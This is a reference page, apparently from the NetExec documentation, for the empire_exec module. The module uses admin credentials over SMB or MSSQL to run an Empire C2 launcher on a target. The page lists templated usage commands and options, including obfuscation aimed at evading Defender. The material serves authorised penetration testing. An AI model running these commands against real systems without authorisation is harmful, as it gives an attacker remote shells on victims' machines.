# `empire_exec`

> Uses Empire's RESTful API to generate a launcher for the specified listener and executes it

<p class="nxc-badges"><span class="nxc-badge nb-admin">Admin</span> <span class="nxc-badge nb-ph-execution">Execution</span> <span class="nxc-badge nb-cat">Privilege Escalation</span> <span class="nxc-badge nb-proto">smb</span> <span class="nxc-badge nb-proto">mssql</span></p>

| | |
|---|---|
| **Access tier** | You have admin-level access |
| **Phase** | :material-flash: Execution / shells |
| **Protocols** | `smb`, `mssql` |
| **Requires** | `admin-cred`, `empire-listener` |
| **Produces** | <span class="nxc-badge nb-prod-hot">shell</span> |

!!! warning "Extra prerequisite"

    On top of the access tier above, this needs **an Empire listener**.

!!! tip "When to use it"

    Executes an Empire C2 launcher via WMI/service exec.

!!! danger "Opsec — loud"

    Downloads and executes a stager; AV/EDR likely to flag Empire payloads.

??? note "Module options (`-o KEY=value`)"

    | Option | Description |
    |---|---|
    | `LISTENER` | Listener name to generate the launcher for |
    | `SSL` | True if the listener is using SSL/TLS |
    | `OBFUSCATE` | True if you want to use the built-in Obfuscation (that calls Invoke-Obfuscate) |
    | `OBFUSCATE_CMD` | Override Invoke-Obfuscation command (Default is "Token,All,1" and is picked up by Defender) |

## Usage

=== "smb"

    ```bash
    nxc smb <target> -u <user> -p <pass> -M empire_exec -o LISTENER=<value>
    ```

=== "mssql"

    ```bash
    nxc mssql <target> -u <user> -p <pass> -M empire_exec -o LISTENER=<value>
    ```

Options: `LISTENER`, `SSL`, `OBFUSCATE`, `OBFUSCATE_CMD` — pass with `-o KEY=value`.

## See also

[`smb` protocol](../protocols/smb.md) · [`mssql` protocol](../protocols/mssql.md) · [Methodology / kill-chain](../methodology/index.md)

---

<small>Source: `nxc/modules/empire_exec.py` (128 lines)</small>
